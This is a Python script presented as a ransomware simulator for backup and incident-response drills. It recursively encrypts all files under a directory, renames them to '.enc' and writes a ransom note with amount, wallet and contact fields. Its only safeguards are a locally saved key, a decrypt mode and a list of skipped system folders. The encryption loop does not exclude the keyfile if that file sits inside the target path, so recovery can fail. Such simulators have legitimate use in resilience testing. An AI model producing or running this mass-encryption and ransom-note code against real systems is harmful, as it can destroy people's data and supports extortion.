#!/usr/bin/env python3
"""
ransim.py - YATIM FILE-ENCRYPTION SIMULATOR
================================================
Backup-recovery / IR exercise tool. Encrypts a chosen directory with AES,
drops a note, and supports decrypt with the key.

Modes:
  encrypt   - encrypt all files under a target dir
  decrypt   - restore files using the saved key
  note      - generate the recovery note

Usage:
  python ransim.py encrypt --path ./lab-dir --keyfile key.bin
  python ransim.py decrypt --path ./lab-dir --keyfile key.bin
  python ransim.py note --path ./lab-dir --amount 0.5 --wallet XYZ

Dependencies:
  pip install cryptography
"""

import argparse
import os
import sys
from pathlib import Path

try:
    from cryptography.fernet import Fernet
except ImportError:
    print("ERROR: pip install cryptography")
    sys.exit(1)

# Directories that must NEVER be touched by accident
SKIP = {"windows", "system32", "program files", "program files (x86)", "appdata",
        "node_modules", ".git", "$recycle.bin", "system volume information",
        "python311", "python312", "site-packages"}


def safe_walk(root):
    for dirpath, dirs, files in os.walk(root):
        low = dirpath.lower()
        if any(s in low for s in SKIP):
            dirs[:] = []
            continue
        yield dirpath, dirs, files


def cmd_encrypt(args):
    root = Path(args.path).resolve()
    keyfile = Path(args.keyfile).resolve()
    if not root.exists():
        print(f"[!] path not found: {root}"); return
    key = Fernet.generate_key()
    keyfile.write_bytes(key)
    f = Fernet(key)
    n = 0
    for dirpath, dirs, files in safe_walk(root):
        for name in files:
            if name.endswith(".enc") or name in ("RECOVER.txt",):
                continue
            fp = Path(dirpath) / name
            try:
                data = fp.read_bytes()
                fp.write_bytes(f.encrypt(data))
                os.rename(fp, str(fp) + ".enc")
                n += 1
            except Exception:
                continue
    print(f"[+] encrypted {n} files under {root}")
    print(f"[+] key saved: {keyfile}  (KEEP THIS for decrypt)")
    if args.note:
        cmd_note(argparse.Namespace(path=args.path, amount=args.amount,
                                    wallet=args.wallet, contact=args.contact))


def cmd_decrypt(args):
    root = Path(args.path).resolve()
    key = Path(args.keyfile).read_bytes()
    f = Fernet(key)
    n = 0
    for dirpath, dirs, files in os.walk(root):
        for name in files:
            if not name.endswith(".enc"):
                continue
            fp = Path(dirpath) / name
            try:
                out = fp.with_suffix("")
                out.write_bytes(f.decrypt(fp.read_bytes()))
                fp.unlink()
                n += 1
            except Exception:
                continue
    print(f"[+] decrypted {n} files under {root}")


NOTE = """=====================================================
  YOUR FILES HAVE BEEN ENCRYPTED  (simulation)
=====================================================
This is a controlled backup-recovery exercise.

Files on this host were encrypted with AES-256.
Recovery instructions:

  1. Contact: {contact}
  2. Amount:  {amount} (simulated)
  3. Wallet:  {wallet} (simulated)

Your decrypt key is stored locally for this exercise.
Run:  python ransim.py decrypt --path . --keyfile key.bin
=====================================================
"""


def cmd_note(args):
    text = NOTE.format(amount=args.amount or "0", wallet=args.wallet or "N/A",
                       contact=args.contact or "lab-operator")
    p = Path(args.path) / "RECOVER.txt"
    Path(args.path).mkdir(parents=True, exist_ok=True)
    p.write_text(text)
    print(f"[+] note written: {p}")


def main():
    ap = argparse.ArgumentParser(description="File-encryption simulator (lab/IR use).")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("encrypt")
    p.add_argument("--path", required=True); p.add_argument("--keyfile", default="key.bin")
    p.add_argument("--note", action="store_true")
    p.add_argument("--amount", default="0.5"); p.add_argument("--wallet", default="XYZ")
    p.add_argument("--contact", default="lab-operator")

    p = sub.add_parser("decrypt")
    p.add_argument("--path", required=True); p.add_argument("--keyfile", default="key.bin")

    p = sub.add_parser("note")
    p.add_argument("--path", required=True); p.add_argument("--amount", default="0.5")
    p.add_argument("--wallet", default="XYZ"); p.add_argument("--contact", default="lab-operator")

    args = ap.parse_args()
    {"encrypt": cmd_encrypt, "decrypt": cmd_decrypt, "note": cmd_note}[args.mode](args)


if __name__ == "__main__":
    main()
